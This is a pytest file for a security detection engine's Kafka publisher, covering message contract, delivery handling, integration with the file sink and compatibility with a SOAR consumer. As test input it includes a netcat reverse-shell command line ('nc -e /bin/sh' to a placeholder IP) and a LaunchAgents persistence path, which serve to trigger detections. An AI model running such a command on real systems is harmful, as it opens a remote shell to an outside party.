"""File 14: real Kafka publishing alongside the existing detections.jsonl
file output.

Covers KafkaDetectionPublisher's own contract (message key/value/headers,
delivery success/failure handling, no secrets, no crash-on-failure) using
a deterministic in-memory fake producer -- no real broker needed or used
-- plus DetectionEngine-level integration (file write still happens,
Kafka publish is additive and never destructive of it), and a documented
compatibility proof against soar-engine's own KafkaDetectionSource
decode contract (see module docstring in detection/kafka_publisher.py
for why no wire-level envelope is needed).
"""

from __future__ import annotations

import json

import pytest

from detection.behavior_engine import BehaviorEngine
from detection.behaviors import ALL_BEHAVIORS
from detection.engine import DetectionEngine
from detection.kafka_publisher import DEFAULT_TOPIC, HEADER_EVENT_ID, KafkaDetectionPublisher
from detection.models import Detection
from detection.rule_engine import RuleEngine
from detection.rules import ALL_RULES
from detection.sink import RotatingJSONLWriter

from .factories import file_event, iso, process_event


class FakeKafkaProducer:
    """Deterministic in-memory double for confluent_kafka.Producer's real
    interface -- no real broker involved. `deliver_immediately=True`
    (the default) invokes the on_delivery callback synchronously inside
    produce(), matching the timing tests need to assert on without a
    background poll loop; set to False to simulate messages staying
    outstanding until flush()/poll() -- see FakeKafkaProducer(fail=True)
    for the delivery-failure path."""

    def __init__(self, *, fail: bool = False, raise_on_produce: bool = False, deliver_immediately: bool = True):
        self.messages: list[dict] = []
        self.fail = fail
        self.raise_on_produce = raise_on_produce
        self.deliver_immediately = deliver_immediately
        self._pending_callbacks: list = []

    def produce(self, topic, key, value, headers, on_delivery=None):
        if self.raise_on_produce:
            raise BufferError("simulated local queue full")
        self.messages.append({"topic": topic, "key": key, "value": value, "headers": headers})
        if on_delivery is not None:
            if self.deliver_immediately:
                err = _FakeKafkaError("simulated delivery failure") if self.fail else None
                on_delivery(err, None)
            else:
                self._pending_callbacks.append(on_delivery)

    def poll(self, timeout):
        return 0

    def flush(self, timeout=10.0):
        for cb in self._pending_callbacks:
            err = _FakeKafkaError("simulated delivery failure") if self.fail else None
            cb(err, None)
        self._pending_callbacks = []
        return 0


class _FakeKafkaError:
    def __str__(self):
        return "simulated delivery failure"


def _real_detection() -> Detection:
    """A real Detection, produced through the actual rule engine -- not
    a hand-built literal -- matching this test suite's own established
    convention (test_engine.py, test_behaviors.py, test_rules.py: no
    test file constructs a bare Detection(...) directly)."""
    rule_engine = RuleEngine(ALL_RULES)
    detections = rule_engine.evaluate(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0)))
    assert detections, "expected the persistence rule to fire on a LaunchAgents write"
    return detections[0]


class TestPublisherMessageContract:
    def test_stable_detection_id_becomes_the_message_key(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)

        assert producer.messages[0]["key"] == detection.detection_id.encode("utf-8")

    def test_publishing_the_same_detection_twice_uses_the_same_key(self):
        # Step 2: "Do not generate a different ID every time the same
        # detection is published" -- publish() derives the key purely
        # from detection.detection_id, never a fresh id per call.
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)
        publisher.publish(detection)

        assert producer.messages[0]["key"] == producer.messages[1]["key"]

    def test_message_value_is_exactly_detection_to_json(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)

        assert producer.messages[0]["value"] == detection.to_json().encode("utf-8")

    def test_required_event_fields_present_in_the_published_value(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)

        payload = json.loads(producer.messages[0]["value"])
        for field in ("detection_id", "category", "severity", "risk_score", "host", "title", "generated_at"):
            assert field in payload

    def test_topic_defaults_to_the_shared_aisoc_detections_topic(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())
        assert producer.messages[0]["topic"] == DEFAULT_TOPIC == "aisoc.detections.events"

    def test_event_id_header_matches_detection_id(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)

        headers = dict(producer.messages[0]["headers"])
        assert headers[HEADER_EVENT_ID] == detection.detection_id.encode("utf-8")

    def test_no_secret_shaped_field_anywhere_in_headers(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())
        headers = dict(producer.messages[0]["headers"])
        for fragment in ("token", "password", "secret", "api_key", "webhook", "credential", "authorization"):
            assert not any(fragment in k.lower() for k in headers)


class TestDeliverySemantics:
    def test_successful_delivery_increments_delivered_count(self):
        producer = FakeKafkaProducer(fail=False)
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())
        assert publisher.delivered_count == 1
        assert publisher.failed_count == 0

    def test_delivery_failure_increments_failed_count_not_delivered(self):
        producer = FakeKafkaProducer(fail=True)
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())
        assert publisher.failed_count == 1
        assert publisher.delivered_count == 0

    def test_delivery_failure_does_not_raise_out_of_publish(self):
        producer = FakeKafkaProducer(fail=True)
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())  # must not raise

    def test_local_queue_full_is_handled_safely_not_raised(self):
        producer = FakeKafkaProducer(raise_on_produce=True)
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())  # must not raise
        assert publisher.failed_count == 1

    def test_deferred_delivery_resolved_on_flush(self):
        producer = FakeKafkaProducer(fail=False, deliver_immediately=False)
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        publisher.publish(_real_detection())
        assert publisher.delivered_count == 0  # not yet -- callback deferred
        publisher.flush()
        assert publisher.delivered_count == 1


class TestEngineIntegration:
    def _build_engine(self, output_dir, *, kafka_publisher=None):
        sink = RotatingJSONLWriter(directory=output_dir)
        engine = DetectionEngine(RuleEngine(ALL_RULES), BehaviorEngine(ALL_BEHAVIORS), sink, kafka_publisher=kafka_publisher)
        return engine, sink

    def test_kafka_disabled_by_default_file_path_unchanged(self, tmp_path):
        # No kafka_publisher passed at all -- byte-for-byte the same
        # DetectionEngine behavior as before File 14.
        input_dir = tmp_path / "normalized"
        input_dir.mkdir()
        output_dir = tmp_path / "detections"
        (input_dir / "normalized_events.jsonl").write_text(json.dumps(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0))) + "\n")

        engine, sink = self._build_engine(output_dir)
        engine.run_once(input_dir)
        sink.close()

        assert engine.kafka_publisher is None
        detections = (output_dir / "detections.jsonl").read_text().strip().splitlines()
        assert len(detections) == 1

    def test_kafka_enabled_publishes_alongside_file_write(self, tmp_path):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        input_dir = tmp_path / "normalized"
        input_dir.mkdir()
        output_dir = tmp_path / "detections"
        (input_dir / "normalized_events.jsonl").write_text(json.dumps(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0))) + "\n")

        engine, sink = self._build_engine(output_dir, kafka_publisher=publisher)
        engine.run_once(input_dir)
        sink.close()

        file_detections = (output_dir / "detections.jsonl").read_text().strip().splitlines()
        assert len(file_detections) == 1  # file write still happened
        assert len(producer.messages) == 1  # AND Kafka publish happened
        file_detection_id = json.loads(file_detections[0])["detection_id"]
        kafka_detection_id = json.loads(producer.messages[0]["value"])["detection_id"]
        assert file_detection_id == kafka_detection_id  # same detection, both outputs

    def test_kafka_publish_exception_does_not_crash_the_processing_loop(self, tmp_path):
        class _ExplodingPublisher:
            def publish(self, detection):
                raise RuntimeError("simulated Kafka client failure")

        input_dir = tmp_path / "normalized"
        input_dir.mkdir()
        output_dir = tmp_path / "detections"
        # Two detections in the input so we can prove the loop kept going
        # past the first (failed) Kafka publish attempt.
        with open(input_dir / "normalized_events.jsonl", "w") as fh:
            fh.write(json.dumps(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0))) + "\n")
            fh.write(json.dumps(process_event("nc", "/usr/bin/nc", ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"], pid=301, timestamp=iso(1))) + "\n")

        engine, sink = self._build_engine(output_dir, kafka_publisher=_ExplodingPublisher())
        count = engine.run_once(input_dir)  # must not raise
        sink.close()

        assert count == 2
        file_detections = (output_dir / "detections.jsonl").read_text().strip().splitlines()
        assert len(file_detections) == 2  # both still written to file despite Kafka always failing

    def test_file_write_failure_still_propagates_unchanged(self, tmp_path):
        # Step 5/7: Kafka must not become MORE forgiving than the
        # existing, established file-write failure behavior -- a broken
        # sink must still surface as a real error, exactly as before
        # File 14 (this is a regression check, not new behavior).
        class _BrokenSink(RotatingJSONLWriter):
            def write(self, detection):
                raise OSError("simulated disk full")

        input_dir = tmp_path / "normalized"
        input_dir.mkdir()
        output_dir = tmp_path / "detections"
        (input_dir / "normalized_events.jsonl").write_text(json.dumps(file_event("/Users/x/Library/LaunchAgents/evil.plist", timestamp=iso(0))) + "\n")

        broken_sink = _BrokenSink(directory=output_dir)
        engine = DetectionEngine(RuleEngine(ALL_RULES), BehaviorEngine(ALL_BEHAVIORS), broken_sink)
        with pytest.raises(OSError):
            engine.run_once(input_dir)


class TestSoarCompatibilityContract:
    """Proves detection.to_json()'s exact output is directly consumable
    by soar-engine's KafkaDetectionSource decode contract, without an
    adapter -- see detection/kafka_publisher.py's module docstring for
    the full reasoning. Cross-service source import isn't possible here
    (per this project's own per-service isolation convention, confirmed
    across every prior phase) -- so this test reproduces the SPECIFIC,
    minimal decode logic soar_engine/detection_source.py's
    KafkaDetectionSource actually applies (verified by reading that
    module directly during File 14's own inspection), as a documented,
    intentionally-narrow compatibility proof rather than a full
    cross-service integration test."""

    @staticmethod
    def _simulate_soar_side_decode(raw_value: bytes, header_event_id: bytes | None):
        # Mirrors soar_engine/detection_source.py's KafkaDetectionSource.
        # events()/_validate_decoded()/_event_id_from_detection() exactly:
        # the message value IS the detection (no envelope unwrap), and
        # schema_version (if present) must be 1.
        payload = json.loads(raw_value)
        assert isinstance(payload, dict)
        version = payload.get("schema_version")
        assert version is None or version == 1
        detection_id = payload.get("detection_id")
        event_id = (header_event_id.decode() if header_event_id else None) or (detection_id if isinstance(detection_id, str) and detection_id else None)
        assert event_id is not None
        return {"event_id": event_id, "detection": payload}

    def test_published_message_decodes_correctly_on_the_soar_side(self):
        producer = FakeKafkaProducer()
        publisher = KafkaDetectionPublisher(bootstrap_servers="fake:9092", producer=producer)
        detection = _real_detection()

        publisher.publish(detection)
        msg = producer.messages[0]

        decoded = self._simulate_soar_side_decode(msg["value"], dict(msg["headers"]).get(HEADER_EVENT_ID))

        assert decoded["event_id"] == detection.detection_id
        assert decoded["detection"]["detection_id"] == detection.detection_id
        assert decoded["detection"]["category"] == detection.category
        assert decoded["detection"]["host"] == detection.host
